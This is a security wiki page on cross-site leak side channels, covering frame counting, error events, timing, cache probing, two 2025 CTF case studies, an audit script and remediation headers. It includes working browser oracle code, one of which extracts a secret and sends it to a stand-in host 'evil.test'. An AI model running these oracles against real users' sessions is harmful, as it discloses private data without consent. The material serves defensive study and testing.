# XS-Leaks

Cross-site leaks (XS-Leaks) are side channels that let an attacker's page infer facts about a victim's authenticated state on *another* origin — whether a search returned results, whether an account exists, whether a document is shared with them — without ever reading a single byte of the cross-origin response.

> [!warning] Authorized use only
> XS-Leak proof-of-concepts run inside a real user's browser and interrogate their real session on a third-party site. Build and run them only against applications you own or that appear in a signed engagement scope, using test accounts you have been issued. Never point a leak oracle at a production account belonging to someone who has not consented.

---

## Overview

The [[Same-Origin-Policy]] stops `evil.test` from *reading* `target.example`. It does not stop `evil.test` from *observing* the browser's reaction to loading `target.example`: whether an `error` event fired, how many frames the document created, how long the load took, whether the URL redirected, whether a subresource was already cached. Each of those observations is a **one-bit oracle**, and a one-bit oracle repeated a few hundred times reconstructs a secret.

That is the whole class. The canonical reference is the community-maintained **XS-Leaks Wiki** at <https://xsleaks.dev/>, which organises the field into attack categories (XS-Search, Window References, Error Events, Frame Counting, Navigations, Cache Probing, Element leaks, ID Attribute, postMessage Broadcasts, CSS Tricks, and a Timing Attacks family covering Clocks, Network Timing, the Performance API, Execution Timing, Hybrid Timing and Connection Pool) and a matching set of defence pages.

Three properties distinguish XS-Leaks from neighbouring bugs:

| | Reads the response? | Needs a bug in the target? | Defeated by |
| --- | --- | --- | --- |
| [[Cross-Site-Scripting(XSS)]] | Yes — same origin | Yes | Output encoding, CSP, Trusted Types |
| [[Cross-Origin-Resource-Sharing-(CORS)]] misconfiguration | Yes — target opted in | Yes (bad ACAO) | Correct allowlisting |
| [[Cross-site-Request-Forgery-(CSRF-XSRF)]] | No — writes only | No | Tokens, `SameSite` |
| **XS-Leaks** | **No — measures only** | **Often no** | Browser isolation + opt-in headers |

The last column is the uncomfortable one: an XS-Leak is frequently not a coding defect in the target at all. It is an emergent property of the web platform, and the fixes are largely **opt-in headers** that the target has to send.

**The attacker's model**

1. Find a target endpoint whose *observable behaviour* differs based on victim-specific state — a search endpoint, an ACL-gated document, an "is this email registered" page.
2. Pick a channel that makes that difference observable cross-origin.
3. Wrap it in a function returning a boolean.
4. Binary-search or brute-force the secret with that boolean.

---

## The oracle in practice: XS-Search

XS-Search is the archetype, so it is worth walking end to end. Suppose `target.example` has a search page that is rendered differently for hits and misses:

```php
<?php
// /search.php on target.example — deliberately state-dependent output
$q    = $_GET['q'] ?? '';
$rows = search_current_users_private_messages($q);   // scoped to the session
?>
<h1>Results for <?= htmlspecialchars($q) ?></h1>
<?php if (count($rows) === 0): ?>
  <p>No messages matched.</p>
<?php else: ?>
  <?php foreach ($rows as $r): ?>
    <iframe class="preview" src="/message/<?= (int)$r['id'] ?>/preview"></iframe>
  <?php endforeach; ?>
<?php endif; ?>
```

Each result renders an `<iframe>`. `window.length` — the number of child frames — is one of the **very few properties readable on a cross-origin `WindowProxy`** (alongside `closed`, `frames`, `top`, `parent`, `opener`, `self`, `postMessage`, `blur`, `focus` and `close`). So the attacker gets `count(rows) > 0` for free:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><title>XS-Search oracle</title></head>
<body>
<script>
const TARGET = 'https://target.example/search.php?q=';

// One bit: does this query match anything in the victim's private messages?
function matches(query) {
  return new Promise(resolve => {
    const f = document.createElement('iframe');
    f.style.display = 'none';
    f.src = TARGET + encodeURIComponent(query);
    f.onload = () => {
      // Cross-origin: contentWindow.length is readable, everything else is not.
      const n = f.contentWindow.length;
      f.remove();
      resolve(n > 0);
    };
    document.body.appendChild(f);
  });
}

// Reconstruct a secret one character at a time.
async function extract(prefix, alphabet) {
  let found = prefix;
  outer: while (true) {
    for (const c of alphabet) {
      if (await matches(found + c)) { found += c; continue outer; }
    }
    return found;
  }
}

extract('CONF-', '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ')
  .then(secret => navigator.sendBeacon('https://evil.test/log', secret));
</script>
</body>
</html>
```

Everything after this section is a variation on `matches()` — a different channel producing the same boolean.

---

## Channel: error events

Loading a cross-origin URL as a subresource and listening for `load` versus `error` distinguishes success responses from error responses.

```html
<script>
// Does this object exist / is it visible to the victim?
function existsViaImage(url) {
  return new Promise(resolve => {
    const img = new Image();
    img.onload  = () => resolve(true);   // a real image came back
    img.onerror = () => resolve(false);  // 404 / 403 / non-image error page
    img.src = url;
  });
}

existsViaImage('https://target.example/avatar/42.png').then(console.log);
</script>
```

`<script>`, `<link rel="stylesheet">`, `<video>` and CSS `url()` give equivalent oracles with different MIME expectations.

> [!note]
> What a `<script>` error actually means has changed. Modern engines apply **Opaque Response Blocking / Cross-Origin Read Blocking** to cross-origin `no-cors` responses whose MIME type is not script-like, which fires `error` even for a `200 OK`. The XS-Leaks Wiki tracks these as *CORB Leaks* and *CORP Leaks* — they are simultaneously a mitigation for one leak and a channel for another. Always determine empirically what your oracle is measuring in the specific browser under test.

**What closes it:** `Cross-Origin-Resource-Policy: same-origin` on the resource. Per MDN, CORP blocks cross-origin **`no-cors` subresource loads** outright, so the embed never happens and no status-dependent event can fire. It does **not** apply to navigations, so it is not a substitute for framing protection.

---

## Channel: frame counting

`window.length` on a cross-origin window is the cleanest oracle on the web, because it is spec-mandated to be readable. It works through an `<iframe>` (as in the XS-Search example) or through a popup. The XS-Leaks Wiki gives the popup form as:

```javascript
var win = window.open('https://example.org');
setTimeout(() => {
  console.log("%d iframes detected", win.length);
}, 2000);
```

The two delivery mechanisms have **different defences**, and conflating them is the most common mistake in remediation advice:

| Delivery | Blocked by | *Not* blocked by |
| --- | --- | --- |
| `<iframe>` | `frame-ancestors` / `X-Frame-Options`, `SameSite` cookies | COOP |
| `window.open()` popup | `Cross-Origin-Opener-Policy: same-origin` | `frame-ancestors`, `X-Frame-Options` |

A site that ships `X-Frame-Options: DENY` and considers frame counting handled is still leaking through popups. Per MDN, `Cross-Origin-Opener-Policy: same-origin` places the document in a separate browsing context group and **severs `window.opener`** for cross-origin documents, which destroys the attacker's handle and with it `win.length`.

---

## Channel: navigations and window references

Even without counting frames, the *fate* of a navigation leaks state. Did `/document/9f2a` render, or redirect to `/login`? Did it 404?

```html
<script>
// Popup-based navigation oracle: the target either serves the document
// (creating child frames / staying on-origin) or bounces to a login page.
async function isVisible(id) {
  const w = window.open('https://target.example/document/' + id, '_blank',
                        'width=100,height=100,left=9999,top=9999');
  await new Promise(r => setTimeout(r, 1500));
  const n = w.length;          // still readable cross-origin
  const gone = w.closed;       // COOP severing shows up here
  w.close();
  return { frames: n, severed: gone };
}
</script>
```

Related sub-channels the XS-Leaks Wiki catalogues under *Navigations* and *Window References*:

- **`history.length`** on a window the attacker opened — the count grows if the target performed a client-side redirect.
- **Resource Timing entries.** `performance.getEntriesByName(url)` records cross-origin loads; the entry's existence and total duration are observable even when `Timing-Allow-Origin` is absent and the detailed fields are zeroed. Redirect behaviour has historically been inferable from these entries, and engines have progressively restricted which fields are exposed — verify against the browser in scope rather than against a blog post.
- **Download detection** — a response with `Content-Disposition: attachment` does not navigate the window, leaving the attacker's URL in place; the difference is observable.

---

## Channel: timing

Timing turns "how the server behaved" into a measurable quantity.

```html
<script>
// Naive execution/network timing oracle.
async function timeLoad(url) {
  const t0 = performance.now();
  await new Promise(res => {
    const f = document.createElement('iframe');
    f.style.display = 'none';
    f.onload = res; f.onerror = res;
    f.src = url;
    document.body.appendChild(f);
  });
  return performance.now() - t0;   // clamped — see below
}

// Repeat and take a median; a single sample is noise.
async function median(url, n = 25) {
  const xs = [];
  for (let i = 0; i < n; i++) xs.push(await timeLoad(url + '&cb=' + Math.random()));
  xs.sort((a, b) => a - b);
  return xs[Math.floor(n / 2)];
}
</script>
```

The clock itself is deliberately blunted. MDN states that `performance.now()` is *"coarsened based on whether or not the document is cross-origin isolated"*, with a resolution of **5 microseconds in isolated contexts and 100 microseconds in non-isolated contexts**. Different engines have applied different clamps over time, so a technique that worked on one browser-version pair may be dead on another.

Attackers responded by removing the clock from the equation:

- **Connection-pool attacks** saturate the browser's per-host socket pool and infer the target's response time from *when the attacker's own queued request is released* — no high-resolution clock needed.
- **Timeless timing attacks** — Van Goethem, Pöpper, Joosen and Vanhoef, USENIX Security 2020 — send two requests inside a single packet over HTTP/2 so they are processed concurrently, then read the *order* of the responses. Because the comparison happens after network jitter has already been applied equally to both, the technique measures relative server-side timing differences far below the jitter floor. This is not browser-clock-dependent, so timer clamping does not mitigate it.
- **Hybrid timing** combines a coarse clock with an amplifier: make the target do the work N times so a sub-clamp difference becomes a supra-clamp one.

---

## Channel: cache probing

If the victim previously visited `target.example`, subresources of that site sit in the HTTP cache. A cached fetch completes far faster than a network fetch, so "was this cached?" answers "did the victim visit this page / see this object?". The XS-Leaks Wiki's technique aborts the request before it can *populate* the cache, so the probe is non-destructive:

```javascript
// Shape of the XS-Leaks Wiki cache-probing primitive.
async function ifCached(url, purge = false) {
  const controller = new AbortController();
  const wait_time  = purge ? 3 : 9;             // ms — tuned per environment
  const timeout    = setTimeout(() => controller.abort(), wait_time);
  try {
    await fetch(url, { mode: 'no-cors', credentials: 'omit',
                       signal: controller.signal, cache: 'force-cache' });
    clearTimeout(timeout);
    return true;    // completed inside the tiny window => served from cache
  } catch {
    return false;   // aborted => it was going to the network
  }
}
```

**This channel is largely closed by browser cache partitioning**, and that change is the single clearest example of why XS-Leak results expire:

- Chrome partitions the HTTP cache **starting in Chrome 86**, rolled out through late 2020, keying entries on a tuple of the top-level site, the current-frame site and the resource URL (sites expressed as `scheme://eTLD+1`).
- Firefox 85 (January 2021) partitions the **HTTP cache, image cache, favicon cache, HSTS cache and OCSP cache** by top-level site.

With a partitioned cache, entries the victim populated while browsing `target.example` live in a different partition from the ones the attacker's page can reach, so the probe returns nothing useful. Cache probing survives only where partitioning does not apply — same-site contexts, non-partitioned caches or storage layers, and browsers or configurations without it. Note that this is a *browser-side* mitigation the site does not control; the site-side controls are listed under Remediation.

---

## Channel: element-level, CSS and postMessage leaks

- **ID attribute / focus leaks.** Navigating a framed target to `https://target.example/page#secret-id` scrolls to and focuses the element with that `id` if it exists. The embedder cannot read the frame, but it *can* observe its own document losing focus — turning "does an element with this id exist" into a boolean. Framing protections close it.
- **CSS Tricks.** Media queries, `@supports`, font metrics and scrollbar behaviour expose the rendered state of framed content in ways that occasionally leak data-dependent layout.
- **History sniffing via `:visited`** is the historical ancestor of the whole class. Mozilla restricted what CSS and JavaScript can observe about visited-link styling in 2010, and engines have continued tightening it; treat any `:visited` technique as archival unless you have re-verified it.
- **postMessage broadcasts.** A page that calls `postMessage(data, '*')` hands its payload to *any* window holding a reference to it, including an attacker's popup or opener. This is not really a side channel — it is a direct read — and it is the highest-severity item in the family. See [[postMessage-Vulnerabilities]].

---

## Why the results change: a moving target

More than in any other web-security topic, an XS-Leak write-up has a shelf life. Since roughly 2018 the platform has moved substantially:

| Change | Effect on leaks |
| --- | --- |
| `SameSite` cookie defaults | Cross-site subresource and framed loads become **unauthenticated** — most leaks lose their state to leak |
| HTTP cache partitioning (Chrome 86, Firefox 85) | Cache probing across top-level sites stops working |
| Timer coarsening (5 µs isolated / 100 µs non-isolated per MDN) | Fine-grained timing needs amplification or clock-free techniques |
| COOP / COEP / CORP | Give sites explicit, spec'd controls over opener references and subresource embedding |
| Fetch Metadata (`Sec-Fetch-*`), Baseline widely available since March 2023 | Servers can reject cross-site requests before generating a state-dependent response |
| Opaque Response Blocking / CORB | Removes some error-event oracles; introduces others |

Practical consequences for testing and reporting:

- **Always state the browser and version** in which you demonstrated a leak. "Works in Chromium 1xx, not reproducible in Firefox" is a legitimate and useful finding; "XS-Leak in the search endpoint" without an engine is not.
- **Re-verify before reporting.** A technique from a 2019 write-up may be entirely dead.
- **Never present a Chromium behaviour as universal.** Cache partitioning, timer clamps, ORB rules and `SameSite` defaults all differ between engines.

---

## Named case studies (2025)

Two 2025 write-ups chain the channels above into working, reproducible oracles. Both are CTF-context research (a self-run challenge server / a competition challenge, no bug-bounty payout and no confirmed real-world target), so treat the mechanisms as proven and the "does this apply to my target" question as something to re-verify per engine and per server stack.

### Connection-pool socket-priority leak (Salvatore Abello, 2025)

Abello's write-up ("XS(S)-Leak: Leaking Cross-Origin Redirects", 2025-09-18, credited to research alongside 0xAl3ssandro and J0R1AN) extends the generic **Connection-pool attacks** entry above (see "Channel: timing") into a deterministic ordering oracle rather than a statistical timing one. The source states Chromium allows roughly 256 concurrent sockets globally and 6 per origin; when two queued requests share the same scheduling priority, Chromium does not release them FIFO — it breaks the tie by sorting on **port, then scheme, then host, lexicographically**. A request to a numerically/lexically "lower" host wins a freed socket over one to a "higher" host at the same priority.

That tie-break is the oracle: exhaust the global socket pool, free exactly one socket, and race an attacker-chosen hostname against the target request at matching priority. Which one completes first reveals which side of the lexicographic comparison the unknown value falls on. Because the signal is *order of completion*, not a duration measurement, the technique needs no high-resolution clock and is unaffected by timer coarsening.

The write-up demonstrates the primitive two ways:

- **A CTF `localStorage`-flag leak.** The challenge page hex-encodes a flag from `localStorage` and, on a `hashchange` event, fetches `http://<hex(flag)>.challenge-01.babelo.xyz:80` — behind a strict CSP (`nonce` scripts, `connect-src *.DOMAIN`, `frame-ancestors 'none'`) that blocks the usual exfiltration paths. The exploit loop: exhaust all sockets with long-running `fetch()` calls to a `sleepN` endpoint; trigger the challenge's own cross-origin request; send a guessed hostname at matching priority; free one socket and time the guess's completion (source's thresholds: under ~250 ms means the guess sorted lower, over ~600 ms means higher); binary-search the flag one hex character at a time over the charset `0123456789ABCDEF`. The source reports full recovery in roughly 70 seconds.
- **An OIDC-redirect-destination leak.** A demo login flow redirects admins to one hostname and ordinary users to another after `/login`. Because the redirect is a second step after the initial request, the exploit frees and re-blocks the last socket to isolate the pending redirect specifically; frame navigations run at `VeryHigh` priority, so navigating a child frame to a hostname that lexicographically sorts *between* the two candidate redirect targets and timing the stall (~500 ms observed for one branch, near-immediate for the other) distinguishes which of the two the victim was actually redirected to — without the attacker frame ever reading the victim frame's location.

The source also lists, without a full worked demonstration, other applications of the same primitive: cross-origin request counting, delaying POST requests, and leaking the scheme or port of a cross-origin request; it separately flags a possible leak of a Chromium internal (`GroupId.privacy_mode_`) as **unverified**.

Scope and status, stated plainly because they change whether this is worth reporting: the technique is **Chromium-only** (the source makes no claim about Firefox or Safari); Abello reported the underlying socket-scheduling behaviour to the Chrome team, and per the source it was assessed as **likely working as intended (WAI)**, unlikely to be fixed — so **no CVE and no bounty** are cited. Both demonstrations run against the author's own challenge infrastructure, not a disclosed real-world target.

### ETag-length / HTTP 431 / history-length chain (Takeshi Kaneko, 2025)

Kaneko's write-up ("Cross-Site ETag Length Leak", 2025-12-26) documents the `impossible-leak` challenge from SECCON CTF 14 Quals (500 points, solved once), against a purpose-built target: **Node.js + Express + EJS + `express-session`**, notes held in an in-memory `Map`, ETags generated by Express's default `jshttp/etag` (v1.8.1 per the source). The app exposes `GET /` (renders the session's notes, optionally filtered by a `query` parameter) and `POST /new` (appends a note, truncated to 1024 characters) — deliberately without HTML injection, sorting, CSS, or extra subresource loads, which the author notes rules out the usual XS-Leak approaches. What remains exploitable is CSRF on `/new`, which becomes the lever for the whole chain.

1. **Weak `ETag` as a size oracle.** `jshttp/etag`'s weak ETag hex-encodes the body size as its prefix (`W/"{size-hex}-{mtime-hex}"`), so the **number of hex digits changes only at power-of-16 boundaries**. The oracle's usable resolution therefore depends on where the response size sits relative to the nearest boundary — which the attacker controls via CSRF.
2. **Engineering the boundary via CSRF flooding.** The exploit floods notes (via forged `POST /new` requests) padded with `*` until the "miss" case (no matching notes) lands exactly at `0xfff` (4095 bytes, 3-hex-digit ETag) and the "hit" case (one more `<li>` rendered) crosses to `0x1028` (4136 bytes, 4-hex-digit ETag) — turning a normally-indistinguishable size difference into a one-*character* ETag-length delta.
3. **Amplification via HTTP 431.** A previously-seen ETag is echoed back as `If-None-Match` on the next request, so the one-character ETag difference becomes a one-byte difference in the *request* header size. Node's `node:http` caps total request-header size at `max_http_header_size` (the source's PoC targets the default **16 KiB**); padding the request URL to sit exactly on that boundary makes the single byte decisive — under the cap returns `200 OK`, over it returns **431 Request Header Fields Too Large**. The source's worked example pads `query=SECCON{r&` with 15,834 `X` characters to land exactly on this line.
4. **Reading the opaque 431 status via `history.length`.** A cross-origin response's status code is not directly readable, but the source identifies a Chromium quirk: navigations normally *push* a new session-history entry, but a failed navigation to the same URL with an invalid `page_state` causes Chromium's `should_replace_current_entry` (in `navigation_request.cc`) to *replace* the current entry instead. Navigating to the same URL twice, then to `about:blank`, and reading the resulting `history.length` delta distinguishes a `diff === 2` (the second navigation replaced rather than pushed — i.e., it hit 431) from `diff === 3` (both navigations succeeded). Because Chromium caps session history at 50 entries per the source, the exploit closes and reopens the attack window once the count runs high.

Chaining all three yields a per-character binary search: for each candidate character of the secret, binary-search the padding length between the source's tested bounds of 10,000–18,000 bytes using a known-bad probe, confirm the boundary flip via the `history.length` diff, and exfiltrate hits with `navigator.sendBeacon`. The source's sample run recovers the flag **`SECCON{lumiose_city}`**. The write-up also notes a degenerate variant found in an unrelated CTF challenge (*Ippon Practice Tool*, Full Weak Engineer CTF 2025) where a zero-result search omits the `ETag` header entirely via an early `res.end()`, making ETag *presence* rather than *length* the oracle — an unintended solve path in that challenge, not a general technique claim.

Scope, stated as the source states it: verified against **Node.js + Express + `jshttp/etag`**, and the `history.length`/`should_replace_current_entry` navigation behaviour is **Chromium-specific**. The source does mention Apache, Nginx, Tomcat and H2O as servers generally capable of emitting variable-length ETags, but it does not test or claim any of them vulnerable to this specific chain — the demonstrated chain is tied to the CTF target's Node/Express/`jshttp-etag` stack. No CVE and no bounty are cited; the author frames the finding as documented Node/Chromium mechanics composed into a side channel, not as a vulnerability report to either project.

This chain is a concrete instance of the size/status-code oracle family the Detection script above is built to surface — a differing `ETag` and a differing `bytes`/`Content-Length` both show up as "DIFFERS" lines in that script's output, which is exactly the signal that would have flagged it during a white-box audit.

---

## Impact

| Leak | What the attacker learns | Typical severity |
| --- | --- | --- |
| XS-Search over private messages / documents / email | Character-by-character extraction of confidential content | High–Critical |
| "Is this account registered / is this user a member of group X" | User enumeration, targeted phishing, deanonymisation | Medium–High |
| "Does the victim have access to document D" | Membership in a private org, project or investigation | Medium–High |
| Deanonymisation ("is the visitor logged in as user U") | Links a pseudonymous browser to a real identity | High in high-risk contexts |
| Visited-page / cache history inference | Browsing history disclosure | Medium |
| Admin-panel reachability from the victim's network | Confirms an internal target for a follow-on attack | Medium |
| `postMessage(…, '*')` broadcast of tokens | Direct credential or token theft — not a side channel at all | Critical |
| Connection-pool socket-priority release order (Abello) | `localStorage` values (via a self-triggered hostname fetch) and which of two candidate hosts a login redirect went to | Medium in the demonstrated CTF/demo context; depends on what the raced hostname or redirect encodes |
| ETag-length / HTTP 431 / `history.length` chain (Kaneko) | Character-by-character extraction of a reflected query value (recovered a CTF flag in the source) | Medium in the demonstrated CTF context; depends on what the sized response encodes |

Severity is context-driven. The same "does this search return results" oracle is a low-severity curiosity on a public blog and a critical finding on a whistleblowing platform, a healthcare portal or an internal HR system. Frame impact around **who the victim is** and **what one bit reveals about them**, not around the mechanics of the channel.

---

## Detection

XS-Leak testing is mostly a **white-box audit of your own responses**, plus a browser harness to confirm the oracle. Work in this order.

**1. Inventory state-dependent responses.** Fetch every candidate endpoint twice — once as user A, once as user B or logged-out — and diff every *externally observable* attribute, not the body.

```python
#!/usr/bin/env python3
"""Diff the cross-origin-observable surface of a URL between two sessions."""
import sys, time, urllib.request, urllib.error

OBSERVABLE = ("location", "content-type", "content-disposition", "content-length",
              "cache-control", "vary", "cross-origin-opener-policy",
              "cross-origin-resource-policy", "content-security-policy",
              "x-frame-options")

def observe(url, cookie):
    req = urllib.request.Request(url, headers={"Cookie": cookie,
                                               "User-Agent": "xsleak-audit/1.0"})
    t0 = time.perf_counter()
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            h, body, status = dict(r.headers), r.read(), r.status
    except urllib.error.HTTPError as e:
        h, body, status = dict(e.headers), e.read(), e.code
    h = {k.lower(): v for k, v in h.items()}
    out = {"status": status, "bytes": len(body),
           "ms": round((time.perf_counter() - t0) * 1000),
           "iframes": body.count(b"<iframe")}      # the classic frame-count oracle
    out.update({k: h[k] for k in OBSERVABLE if k in h})
    return out

url, cookie_a, cookie_b = sys.argv[1], sys.argv[2], sys.argv[3]
a, b = observe(url, cookie_a), observe(url, cookie_b)
for k in sorted(set(a) | set(b)):
    if a.get(k) != b.get(k):
        print(f"DIFFERS  {k:32} A={a.get(k)!r}  B={b.get(k)!r}")
```

```bash
python3 xsleak_diff.py 'https://target.lab.local/search?q=secret' \
  'session=AAA...' 'session=BBB...'
```

Any line printed is a candidate channel: a differing **status code** feeds error events, a differing **iframe count** feeds frame counting, a differing **Location** feeds navigation detection, a differing **timing** feeds timing attacks, a differing **Content-Length** can feed compression/size channels.

**2. Audit the defensive headers on those endpoints.**

```bash
# Verified available: curl
curl -s -D - -o /dev/null "https://target.lab.local/search?q=x" \
  | grep -iE '^(cross-origin-opener-policy|cross-origin-resource-policy|cross-origin-embedder-policy|content-security-policy|x-frame-options|set-cookie|cache-control|vary):'
```

Checklist against that output:

- Session cookie carries `SameSite=Lax` or `Strict`? (If `None`, every cross-site load is authenticated.)
- `Content-Security-Policy: frame-ancestors 'none'` present? (Blocks the iframe delivery path.)
- `Cross-Origin-Opener-Policy: same-origin` present? (Blocks the popup delivery path.)
- `Cross-Origin-Resource-Policy` on images/scripts/JSON? (Blocks error-event oracles.)
- `Cache-Control: no-store` on state-dependent responses? (Blocks cache probing at the source.)
- Does the app read `Sec-Fetch-Site` at all? (Grep the codebase — absence is itself the finding.)

**3. Confirm the oracle in a browser.** Header analysis proves a channel is *possible*; only a running PoC proves it is *real*. Reuse the `matches()` harness from the XS-Search section, serve it locally, and run it in each in-scope engine:

```bash
# Verified available: python3, firefox, chromium, google-chrome
python3 -m http.server 8000        # then open http://127.0.0.1:8000/oracle.html
```

Record, for each engine: whether the oracle works, its accuracy over ~100 trials, and how many trials the full extraction needed. An oracle with 60% accuracy is a different finding from one with 100%.

**4. Test the `SameSite` assumption explicitly.** Load the target inside a cross-site iframe from your PoC host and check whether the framed page renders *logged in*. If it renders logged out, most channels are already dead and the finding should be downgraded — say so rather than reporting the theoretical channel.

**5. Grep for `postMessage` wildcards** while you are in the codebase — it is the one item in this family that is a plain bug with a plain fix.

```bash
grep -rnE "postMessage\s*\(.*,\s*['\"]\*['\"]" --include='*.js' --include='*.ts' .
```

---

## Remediation

There is no single header. Each channel has its own control, and the controls do not substitute for one another.

**Channel-to-defence matrix**

| Channel | Primary control | Does *not* help |
| --- | --- | --- |
| Frame counting / ID leaks via `<iframe>` | `Content-Security-Policy: frame-ancestors 'none'` | COOP |
| Frame counting / navigation leaks via popups | `Cross-Origin-Opener-Policy: same-origin` | `frame-ancestors`, `X-Frame-Options` |
| Error events on subresources | `Cross-Origin-Resource-Policy: same-origin` | COOP, `frame-ancestors` |
| Network timing on subresources | Fetch Metadata resource isolation; constant-time responses | Timer clamping (attacker-side) |
| Connection-pool / timeless timing | Uniform server-side latency, rate limiting | Any header |
| Cache probing | `Cache-Control: no-store`, unpredictable URLs, `Vary: Sec-Fetch-Site` | COOP/CORP |
| `postMessage` broadcast | Explicit `targetOrigin`, never `'*'` | Any of the above |
| All of the above, when auth is cookie-based | `SameSite=Lax`/`Strict` on the session cookie | — |

**1. `SameSite` on session cookies first.** It is the highest-leverage change, because it removes the *state* rather than the *channel*: a cross-site load that is not authenticated has nothing user-specific to leak.

```http
Set-Cookie: session=…; Path=/; HttpOnly; Secure; SameSite=Lax
```

Its limits are real and must be documented: same-site-but-cross-origin sources (a sibling subdomain) still send the cookie; non-cookie auth is unaffected; and leaks about *unauthenticated* state ("does this URL exist") still work. See [[Cookie-Attributes]] and [[SameSite-Cookie-Bypass]].

**2. Ship the isolation headers on state-dependent responses.**

```http
Content-Security-Policy: frame-ancestors 'none'
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
```

Use `Cross-Origin-Opener-Policy: same-origin-allow-popups` where the app must open and keep a reference to a trusted cross-origin window (OAuth, payment flows) — MDN documents that exact use case. Apply `Cross-Origin-Resource-Policy` to avatars, exports, JSON endpoints and any other subresource whose status code varies by permission; `same-site` is the looser variant when siblings need access.

`Cross-Origin-Embedder-Policy: require-corp` (or `credentialless`) plus `COOP: same-origin` yields **cross-origin isolation**, which forces every embedded cross-origin resource to opt in explicitly. Note the trade-off honestly: per MDN, a cross-origin-isolated document also receives the finer 5 µs `performance.now()` resolution. Isolation is the right posture for an application handling sensitive data, but "enable COEP" is not by itself an anti-timing measure.

**3. Reject cross-site requests at the edge with Fetch Metadata.** `Sec-Fetch-Site`, `Sec-Fetch-Mode`, `Sec-Fetch-Dest` and `Sec-Fetch-User` are Baseline widely available since March 2023. The **Resource Isolation Policy** published on web.dev (pseudocode by Lukas Weichselbaum) is the reference implementation:

```text
if not sec-fetch-site: allow                      # older browser, fail open
if sec-fetch-site in ('same-origin','same-site','none'): allow
if sec-fetch-mode == 'navigate' and method == 'GET'
   and sec-fetch-dest not in ('object','embed'): allow
if path in ('/my_CORS_endpoint', '/favicon.png'): allow
reject all others                                  # HTTP 403
```

```php
<?php
// Resource Isolation Policy, PHP edition. Run as early middleware.
$site = $_SERVER['HTTP_SEC_FETCH_SITE'] ?? null;
if ($site !== null && !in_array($site, ['same-origin', 'same-site', 'none'], true)) {
    $mode = $_SERVER['HTTP_SEC_FETCH_MODE'] ?? '';
    $dest = $_SERVER['HTTP_SEC_FETCH_DEST'] ?? '';
    $isPlainNav = ($mode === 'navigate')
               && ($_SERVER['REQUEST_METHOD'] === 'GET')
               && !in_array($dest, ['object', 'embed'], true);

    $allowlist = ['/api/public', '/favicon.ico'];
    if (!$isPlainNav && !in_array($_SERVER['PATH_INFO'] ?? '', $allowlist, true)) {
        header('HTTP/1.1 403 Forbidden');
        exit;
    }
}
```

Read the third clause carefully: the base policy **allows top-level `GET` navigations**, which is exactly the path popups and framed navigations use. Fetch Metadata alone therefore does not close frame counting or navigation leaks — the XS-Leaks Wiki layers a *Framing Isolation Policy* (additionally reject `sec-fetch-dest` of `iframe`/`frame`) and a *Navigation Isolation Policy* on top. Deploy it in report-only/logging mode first; legitimate cross-site embeds will show up in the logs.

**4. Make state-dependent responses uniform where you can.**

- Return the **same status code** for "not found" and "found but not permitted".
- Keep the **frame/element count constant** — render a fixed-size result shell and fill it client-side, rather than emitting one `<iframe>` per hit.
- Pad or chunk responses so `Content-Length` does not track result count.
- Put a floor on response latency for permission-checked endpoints, or answer them from a constant-time path.

**5. Kill cache probing at the source.**

```http
Cache-Control: no-store
Vary: Sec-Fetch-Site
```

`no-store` on any response whose content depends on who is asking; unpredictable, per-user URLs for user content; and `Vary: Sec-Fetch-Site` so an attacker's cross-site probe cannot hit an entry populated by a first-party load. Serving user-generated content from a **separate domain** also helps, and interacts with [[Web-Cache-Deception]] hardening.

**6. Fix `postMessage` targets.**

```javascript
// Bad — any window holding a reference receives this.
otherWindow.postMessage(payload, '*');

// Good — the browser refuses to deliver to any other origin.
otherWindow.postMessage(payload, 'https://app.target.example');
```

**7. Regression-test the headers.** These are opt-in headers on specific paths; a routing change will silently drop them. Assert `COOP`, `CORP`, `frame-ancestors`, `SameSite` and `Cache-Control` in CI for every state-dependent endpoint, using the audit script above as the fixture.

---

## References

- XS-Leaks Wiki (attack taxonomy and defence matrix): <https://xsleaks.dev/>
- XS-Leaks Wiki — *Frame Counting*: <https://xsleaks.dev/docs/attacks/frame-counting/>
- XS-Leaks Wiki — *Error Events*: <https://xsleaks.dev/docs/attacks/error-events/>
- XS-Leaks Wiki — *Cache Probing*: <https://xsleaks.dev/docs/attacks/cache-probing/>
- XS-Leaks Wiki — *Connection Pool*: <https://xsleaks.dev/docs/attacks/timing-attacks/connection-pool/>
- XS-Leaks Wiki — defence pages (*Fetch Metadata*, *COOP*, *CORP*, *Framing Protections*, *SameSite Cookies*, *Partitioned HTTP Cache*, isolation policies): <https://xsleaks.dev/docs/defenses/>
- W3C TAG — *Post-Spectre Web Development*: <https://www.w3.org/TR/post-spectre-webdev/>
- web.dev — *Protect your resources from web attacks with Fetch Metadata* (Resource Isolation Policy): <https://web.dev/articles/fetch-metadata>
- T. Van Goethem, C. Pöpper, W. Joosen, M. Vanhoef — *Timeless Timing Attacks: Exploiting Concurrency to Leak Secrets over Remote Connections*, USENIX Security 2020: <https://www.usenix.org/conference/usenixsecurity20/presentation/van-goethem>
- Chrome for Developers — *Gaining security and privacy by partitioning the cache* (Chrome 86): <https://developer.chrome.com/blog/http-cache-partitioning>
- Mozilla Security Blog — *Firefox 85 Cracks Down on Supercookies* (network/cache partitioning): <https://blog.mozilla.org/security/2021/01/26/supercookie-protections/>
- MDN — `Performance.now()` security requirements (5 µs isolated / 100 µs non-isolated): <https://developer.mozilla.org/en-US/docs/Web/API/Performance/now>
- MDN — `Cross-Origin-Opener-Policy`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Opener-Policy>
- MDN — `Cross-Origin-Resource-Policy`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Resource-Policy>
- MDN — `Sec-Fetch-Site` (Baseline widely available since March 2023): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site>
- MDN — `Set-Cookie` `SameSite`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie>
- Salvatore Abello — *XS(S)-Leak: Leaking Cross-Origin Redirects* (connection-pool socket-priority oracle, 2025-09-18): <https://blog.babelo.xyz/posts/cross-site-subdomain-leak/>
